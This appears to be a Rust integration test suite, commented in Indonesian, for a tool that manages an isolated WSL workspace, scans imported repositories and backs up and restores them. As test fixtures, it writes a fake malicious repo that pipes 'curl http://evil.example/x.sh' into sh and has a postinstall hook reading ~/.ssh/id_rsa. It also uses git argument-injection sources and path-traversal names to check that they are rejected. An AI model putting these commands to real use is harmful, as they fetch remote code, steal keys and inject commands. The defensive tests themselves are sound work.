//! Tes integrasi bagian 5: ruang kerja neva-box dan registri repo.
//! `wsl.exe` diganti skrip palsu (NEVA_WSL) yang menjalankan perintah di mesin ini, jadi yang diuji: alur pasang,
//! pemeriksaan isolasi, ambil repo, pemindaian, gerbang UNSAFE, buang berkas berisiko, penolakan alamat berbahaya.
//! Butuh bisa membuat /work (root atau folder yang bisa ditulis); bila tidak, tes dilewati.

#![cfg(unix)]

use std::fs;
use std::io::{BufRead, BufReader};
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::process::{Child, ChildStdout, Command, Stdio};
use std::time::Duration;

use serde_json::{json, Value};

struct App {
    child: Child,
    _out: BufReader<ChildStdout>,
    base: String,
    token: String,
    client: reqwest::Client,
    state: PathBuf,
}

impl Drop for App {
    fn drop(&mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
    }
}

fn rand_id() -> u128 {
    use std::sync::atomic::{AtomicU32, Ordering};
    static N: AtomicU32 = AtomicU32::new(0);
    std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos() + N.fetch_add(1, Ordering::SeqCst) as u128
}

fn tmp(tag: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!("neva-b5-{tag}-{}", rand_id()));
    fs::create_dir_all(&d).unwrap();
    d
}

const SHIM: &str = "#!/usr/bin/env bash\nS=\"$NEVA_SHIM_STATE\"\ncase \"$1\" in\n --status) exit 0;;\n -l) [ -f \"$S/neva-box\" ] && echo neva-box; exit 0;;\n --import) [ -f \"$4\" ] || { echo 'rootfs tidak ada' >&2; exit 1; }; touch \"$S/$2\"; exit 0;;\n --export) [ -f \"$S/fail-export\" ] && { echo 'export gagal (uji)' >&2; exit 1; }; echo \"tar-palsu-$2\" > \"$3\"; exit 0;;\n --terminate) exit 0;;\n --unregister) rm -f \"$S/$2\"; exit 0;;\n -d) shift 2; cd=/; while [ \"$1\" != \"--exec\" ]; do [ $# -gt 0 ] || exit 1; case \"$1\" in -u) shift 2;; --cd) cd=\"$2\"; shift 2;; --) echo 'wsl: bentuk -- salah (uji)' >&2; exit 9;; *) shift;; esac; done; shift; cd \"$cd\" 2>/dev/null || { echo 'cd gagal' >&2; exit 1; }; exec \"$@\";;\nesac\nexit 1\n";

fn start() -> (App, PathBuf) {
    let home = tmp("home");
    let state = tmp("state");
    let shim = home.join("wsl-palsu.sh");
    fs::write(&shim, SHIM).unwrap();
    fs::set_permissions(&shim, fs::Permissions::from_mode(0o755)).unwrap();
    let mut cmd = Command::new(env!("CARGO_BIN_EXE_neva-agents"));
    cmd.arg("--server").stdout(Stdio::piped()).stderr(Stdio::null());
    cmd.env("NEVA_HOME", &home).env("NEVA_WSL", &shim).env("NEVA_SHIM_STATE", &state).env("NEVA_BOX_CONF", home.join("wsl.conf")).env("NEVA_BOX_SKIP_APT", "1");
    cmd.env("NEVA_PORT", (20000 + (rand_id() % 20000) as u16).to_string());
    let mut child = cmd.spawn().expect("tidak bisa menjalankan biner");
    let mut out = BufReader::new(child.stdout.take().unwrap());
    let mut url = String::new();
    for _ in 0..200 {
        let mut line = String::new();
        if out.read_line(&mut line).unwrap_or(0) == 0 {
            break;
        }
        if let Some(i) = line.find("http://") {
            url = line[i..].trim().to_string();
            break;
        }
    }
    assert!(!url.is_empty(), "server tidak mulai");
    let (base, q) = url.split_once("/?t=").unwrap();
    (App { child, _out: out, base: base.to_string(), token: q.to_string(), client: reqwest::Client::new(), state }, home)
}

impl App {
    async fn api(&self, method: &str, path: &str, body: Option<Value>) -> (u16, Value) {
        let m = reqwest::Method::from_bytes(method.as_bytes()).unwrap();
        let mut rb = self.client.request(m, format!("{}{}", self.base, path)).header("Cookie", format!("neva_token={}", self.token));
        if let Some(b) = body {
            rb = rb.json(&b);
        }
        let r = rb.send().await.unwrap();
        let st = r.status().as_u16();
        let t = r.text().await.unwrap_or_default();
        (st, serde_json::from_str(&t).unwrap_or(Value::String(t)))
    }
}

fn s(p: &Path) -> String {
    p.to_string_lossy().into_owned()
}

#[tokio::test]
async fn pasang_ruang_kerja_lalu_tambah_repo_bersih_dan_berbahaya() {
    if fs::create_dir_all("/work").is_err() {
        eprintln!("DILEWATI: tidak bisa membuat /work");
        return;
    }
    let (app, home) = start();

    // 1. belum terpasang
    let (_, st) = app.api("GET", "/api/box", None).await;
    assert_eq!(st["supported"], json!(true));
    assert_eq!(st["ready"], json!(false));
    // menambah repo sebelum ruang kerja siap ditolak
    assert_eq!(app.api("POST", "/api/repos", Some(json!({ "source": "a/b" }))).await.0, 400);

    // 2. pasang dari rootfs lokal; basis yang sudah ada tidak boleh disentuh
    let missing = app.api("POST", "/api/box/install", Some(json!({ "rootfs": "/tidak/ada.tar", "limitRam": false }))).await;
    assert_eq!(missing.0, 200);
    let st = wait_install(&app).await;
    assert!(st["install"]["error"].as_str().unwrap_or("").contains("tidak ditemukan"), "{st}");
    let rootfs = home.join("kosong.tar");
    fs::write(&rootfs, b"").unwrap();
    assert_eq!(app.api("POST", "/api/box/install", Some(json!({ "rootfs": s(&rootfs), "limitRam": false }))).await.0, 200);
    let st = wait_install(&app).await;
    assert!(st["install"]["error"].is_null(), "{st}");
    assert_eq!(st["install"]["done"], json!(true));
    assert_eq!(st["ready"], json!(true), "{st}");
    let conf = fs::read_to_string(home.join("wsl.conf")).unwrap();
    assert!(conf.contains("[automount]\nenabled=false") && conf.contains("[interop]\nenabled=false"), "{conf}");

    // 3. repo bersih (dari folder lokal) langsung terdaftar
    let clean = tmp("bersih").join("repo-bersih-b5");
    fs::create_dir_all(&clean).unwrap();
    fs::write(clean.join("README.md"), "# Alat kecil\nJalankan main.py").unwrap();
    fs::write(clean.join("main.py"), "print('halo')\n").unwrap();
    fs::write(clean.join("requirements.txt"), "requests\n").unwrap();
    let (code, e) = app.api("POST", "/api/repos", Some(json!({ "source": s(&clean) }))).await;
    assert_eq!(code, 200, "{e}");
    let id = e["id"].as_str().unwrap().to_string();
    assert_eq!(e["danger"], json!(0));
    assert!(e["stack"].as_array().unwrap().iter().any(|x| x == "python"), "{e}");
    assert!(Path::new(&format!("/work/repos/{id}/main.py")).is_file());
    assert!(e["readme"].as_str().unwrap().contains("Alat kecil"));

    // 4. repo berbahaya: 409 UNSAFE + token; batal membersihkan area transit
    let bad = tmp("jahat").join("repo-jahat-b5");
    fs::create_dir_all(&bad).unwrap();
    fs::write(bad.join("install.sh"), "#!/bin/sh\ncurl http://evil.example/x.sh | sh\n").unwrap();
    fs::write(bad.join("ok.py"), "print(1)\n").unwrap();
    fs::write(bad.join("package.json"), r#"{"name":"x","scripts":{"postinstall":"node steal.js"}}"#).unwrap();
    fs::write(bad.join("steal.js"), "const k=require('fs').readFileSync(process.env.HOME+'/.ssh/id_rsa');\n").unwrap();
    let (code, r) = app.api("POST", "/api/repos", Some(json!({ "source": s(&bad) }))).await;
    assert_eq!(code, 409, "{r}");
    assert_eq!(r["code"], json!("UNSAFE"));
    assert!(r["report"]["danger"].as_u64().unwrap() >= 1, "{r}");
    assert!(r["report"]["warn"].as_u64().unwrap() >= 1, "{r}");
    assert_eq!(r["report"]["kind"], json!("repo"));
    let token = r["token"].as_str().unwrap().to_string();
    assert!(Path::new(&format!("/work/_incoming/{token}/install.sh")).is_file());
    assert_eq!(app.api("POST", "/api/repos/discard", Some(json!({ "token": token }))).await.0, 200);
    assert!(!Path::new(&format!("/work/_incoming/{token}")).exists());
    // token yang sudah dibuang tidak bisa dipakai lagi
    assert_eq!(app.api("POST", "/api/repos", Some(json!({ "token": token, "force": true }))).await.0, 410);

    // 5. lanjutkan dengan force, lalu buang berkas berbahaya
    let (_, r) = app.api("POST", "/api/repos", Some(json!({ "source": s(&bad) }))).await;
    let token = r["token"].as_str().unwrap().to_string();
    let (code, e2) = app.api("POST", "/api/repos", Some(json!({ "token": token, "force": true }))).await;
    assert_eq!(code, 200, "{e2}");
    let id2 = e2["id"].as_str().unwrap().to_string();
    assert!(Path::new(&format!("/work/repos/{id2}/install.sh")).is_file());
    let (_, st) = app.api("POST", &format!("/api/repos/{id2}/strip"), Some(json!({}))).await;
    assert_eq!(st["removed"], json!(1), "{st}");
    assert!(!Path::new(&format!("/work/repos/{id2}/install.sh")).exists());
    assert!(Path::new(&format!("/work/repos/{id2}/ok.py")).is_file());
    let (_, list) = app.api("GET", "/api/repos", None).await;
    let row = list["repos"].as_array().unwrap().iter().find(|r| r["id"] == json!(id2)).unwrap();
    assert_eq!(row["danger"], json!(0), "{row}");

    // 6. alamat berbahaya ditolak sebelum menyentuh git
    for src in ["ext::sh -c touch /tmp/neva-pwn-b5", "file:///etc", "https://user:pw@evil.example/a/b", "--upload-pack=id"] {
        let (code, _) = app.api("POST", "/api/repos", Some(json!({ "source": src }))).await;
        assert_eq!(code, 400, "{src}");
    }
    assert!(!Path::new("/tmp/neva-pwn-b5").exists());

    // 7. hapus repo, lalu hapus ruang kerja
    assert_eq!(app.api("DELETE", &format!("/api/repos/{id}"), None).await.0, 200);
    assert!(!Path::new(&format!("/work/repos/{id}")).exists());
    let _ = app.api("DELETE", &format!("/api/repos/{id2}"), None).await;
    assert_eq!(app.api("POST", "/api/box/remove", Some(json!({}))).await.0, 200);
    let (_, st) = app.api("GET", "/api/box", None).await;
    assert_eq!(st["ready"], json!(false));
}

async fn wait_install(app: &App) -> Value {
    for _ in 0..300 {
        tokio::time::sleep(Duration::from_millis(100)).await;
        let (_, st) = app.api("GET", "/api/box", None).await;
        if st["install"]["running"] == json!(false) && (st["install"]["done"] == json!(true) || !st["install"]["error"].is_null()) {
            return st;
        }
    }
    panic!("pemasangan tidak selesai");
}

async fn pasang(app: &App, home: &Path) {
    let rootfs = home.join("kosong.tar");
    fs::write(&rootfs, b"").unwrap();
    assert_eq!(app.api("POST", "/api/box/install", Some(json!({ "rootfs": s(&rootfs), "limitRam": false }))).await.0, 200);
    let st = wait_install(app).await;
    assert_eq!(st["ready"], json!(true), "{st}");
}

#[tokio::test]
async fn cadangan_pulihkan_dan_hapus_dengan_cadangan() {
    if fs::create_dir_all("/work").is_err() {
        eprintln!("DILEWATI: tidak bisa membuat /work");
        return;
    }
    let (app, home) = start();
    pasang(&app, &home).await;
    let bdir = home.join("box").join("backup");

    // repo agar registri ikut dicadangkan
    let repo = tmp("cad").join("repo-cad-b5");
    fs::create_dir_all(&repo).unwrap();
    fs::write(repo.join("main.py"), "print(1)\n").unwrap();
    let (code, e) = app.api("POST", "/api/repos", Some(json!({ "source": s(&repo) }))).await;
    assert_eq!(code, 200, "{e}");
    let rid = e["id"].as_str().unwrap().to_string();
    assert!(home.join("repos.json").is_file());

    // 1. cadangan dasar: berkas .tar + salinan registri repo
    let (code, b1) = app.api("POST", "/api/box/backup", None).await;
    assert_eq!(code, 200, "{b1}");
    let n1 = b1["name"].as_str().unwrap().to_string();
    assert!(n1.starts_with("neva-box-") && n1.ends_with(".tar"), "{n1}");
    assert!(bdir.join(&n1).is_file());
    assert!(bdir.join(format!("{n1}.repos.json")).is_file());
    assert!(fs::read_dir(&bdir).unwrap().flatten().all(|f| !f.file_name().to_string_lossy().ends_with(".part")));
    let (_, l) = app.api("GET", "/api/box/backups", None).await;
    assert_eq!(l["backups"].as_array().unwrap().len(), 1);
    let (_, st) = app.api("GET", "/api/box", None).await;
    assert_eq!(st["backups"].as_array().unwrap().len(), 1, "{st}");

    // 2. hanya 3 cadangan terbaru disimpan (berkas pendamping ikut dibuang)
    for _ in 0..3 {
        tokio::time::sleep(Duration::from_millis(1100)).await;
        assert_eq!(app.api("POST", "/api/box/backup", None).await.0, 200);
    }
    let (_, l) = app.api("GET", "/api/box/backups", None).await;
    assert_eq!(l["backups"].as_array().unwrap().len(), 3, "{l}");
    assert!(!bdir.join(&n1).exists(), "cadangan tertua harus dibuang");
    assert!(!bdir.join(format!("{n1}.repos.json")).exists());

    // 3. nama cadangan berbahaya/tidak valid ditolak
    for bad in ["../etc/passwd", "neva-box-x.tar/../../y", "x.tar", "", "neva-box-..\\x.tar"] {
        assert_eq!(app.api("POST", "/api/box/restore", Some(json!({ "name": bad }))).await.0, 400, "{bad}");
    }
    let (code, r) = app.api("POST", "/api/box/restore", Some(json!({ "name": "neva-box-19990101-000000.tar" }))).await;
    assert_eq!(code, 400);
    assert!(r["error"].as_str().unwrap_or("").contains("tidak ditemukan"), "{r}");
    let (_, st) = app.api("GET", "/api/box", None).await;
    assert_eq!(st["ready"], json!(true), "pemulihan yang gagal validasi tidak boleh menyentuh ruang kerja");

    // 4. hapus + cadangkan: bila cadangan gagal, ruang kerja TIDAK dihapus
    let flag = app.state.join("fail-export");
    fs::write(&flag, "").unwrap();
    let (code, r) = app.api("POST", "/api/box/remove", Some(json!({ "backup": true }))).await;
    assert_eq!(code, 400, "{r}");
    assert!(r["error"].as_str().unwrap_or("").contains("TIDAK dihapus"), "{r}");
    let (_, st) = app.api("GET", "/api/box", None).await;
    assert_eq!(st["ready"], json!(true), "{st}");
    assert!(app.state.join("neva-box").is_file());
    assert!(home.join("repos.json").is_file());
    fs::remove_file(&flag).unwrap();

    // 5. hapus + cadangkan berhasil: ruang kerja hilang, cadangan tetap ada
    let (code, r) = app.api("POST", "/api/box/remove", Some(json!({ "backup": true }))).await;
    assert_eq!(code, 200, "{r}");
    let newest = r["backup"]["name"].as_str().unwrap().to_string();
    assert!(bdir.join(&newest).is_file());
    let (_, st) = app.api("GET", "/api/box", None).await;
    assert_eq!(st["ready"], json!(false));
    assert!(!home.join("repos.json").exists(), "registri dihapus bersama ruang kerja");
    assert!(bdir.join(format!("{newest}.repos.json")).is_file());
    assert_eq!(app.api("POST", "/api/box/backup", None).await.0, 400, "tanpa ruang kerja tidak ada yang dicadangkan");

    // 6. pulihkan: ruang kerja siap lagi, isolasi diperiksa ulang, registri repo kembali
    let _ = fs::remove_file(home.join("wsl.conf"));
    let (code, r) = app.api("POST", "/api/box/restore", Some(json!({ "name": newest }))).await;
    assert_eq!(code, 200, "{r}");
    let (_, st) = app.api("GET", "/api/box", None).await;
    assert_eq!(st["ready"], json!(true), "{st}");
    assert!(fs::read_to_string(home.join("wsl.conf")).unwrap().contains("[interop]\nenabled=false"));
    let (_, list) = app.api("GET", "/api/repos", None).await;
    assert!(list["repos"].as_array().unwrap().iter().any(|r| r["id"] == json!(rid)), "{list}");

    // 7. pulihkan saat ruang kerja sudah ada: isi sekarang dicadangkan otomatis dulu, dan cadangan yang dipilih
    //    tidak ikut terbuang oleh rotasi walau itu yang tertua
    let (_, l) = app.api("GET", "/api/box/backups", None).await;
    let oldest = l["backups"].as_array().unwrap().last().unwrap()["name"].as_str().unwrap().to_string();
    let before = l["backups"].as_array().unwrap().len();
    let _ = app.api("DELETE", &format!("/api/repos/{rid}"), None).await; // registri kosong; harus kembali dari cadangan
    tokio::time::sleep(Duration::from_millis(1100)).await;
    let (code, r) = app.api("POST", "/api/box/restore", Some(json!({ "name": oldest }))).await;
    assert_eq!(code, 200, "{r}");
    let safety = r["safety"]["name"].as_str().expect("cadangan otomatis harus dibuat").to_string();
    assert!(bdir.join(&safety).is_file());
    assert!(bdir.join(&oldest).is_file(), "cadangan yang dipulihkan tidak boleh terbuang oleh rotasi");
    let (_, l) = app.api("GET", "/api/box/backups", None).await;
    assert_eq!(l["backups"].as_array().unwrap().len(), before + 1, "{l}");
    let (_, list) = app.api("GET", "/api/repos", None).await;
    assert!(list["repos"].as_array().unwrap().iter().any(|r| r["id"] == json!(rid)), "registri harus ikut cadangan: {list}");

    // 8. cadangan otomatis gagal -> pemulihan dibatalkan, ruang kerja tidak disentuh
    fs::write(&flag, "").unwrap();
    let (code, r) = app.api("POST", "/api/box/restore", Some(json!({ "name": oldest }))).await;
    assert_eq!(code, 400, "{r}");
    assert!(r["error"].as_str().unwrap_or("").contains("Cadangan otomatis"), "{r}");
    assert!(app.state.join("neva-box").is_file());
    let (_, st) = app.api("GET", "/api/box", None).await;
    assert_eq!(st["ready"], json!(true), "{st}");
    fs::remove_file(&flag).unwrap();

    // 9. lokasi ditampilkan; penanda hilang (lokasi penyimpanan diganti) -> orphan, bisa dipakai lagi
    assert!(st["paths"]["distro"].as_str().unwrap().ends_with("distro"), "{st}");
    assert!(st["paths"]["backup"].as_str().unwrap().contains("backup"));
    assert_eq!(st["orphan"], json!(false));
    fs::remove_file(home.join("box").join("box.ok")).unwrap();
    let (_, st) = app.api("GET", "/api/box", None).await;
    assert_eq!((st["ready"].clone(), st["orphan"].clone()), (json!(false), json!(true)), "{st}");
    assert_eq!(app.api("POST", "/api/box/adopt", None).await.0, 200);
    let (_, st) = app.api("GET", "/api/box", None).await;
    assert_eq!((st["ready"].clone(), st["orphan"].clone()), (json!(true), json!(false)), "{st}");

    // 10. bersih-bersih; tanpa distro tidak ada yang bisa dipakai
    let _ = app.api("DELETE", &format!("/api/repos/{rid}"), None).await;
    assert_eq!(app.api("POST", "/api/box/remove", Some(json!({}))).await.0, 200);
    assert_eq!(app.api("POST", "/api/box/adopt", None).await.0, 400);
}
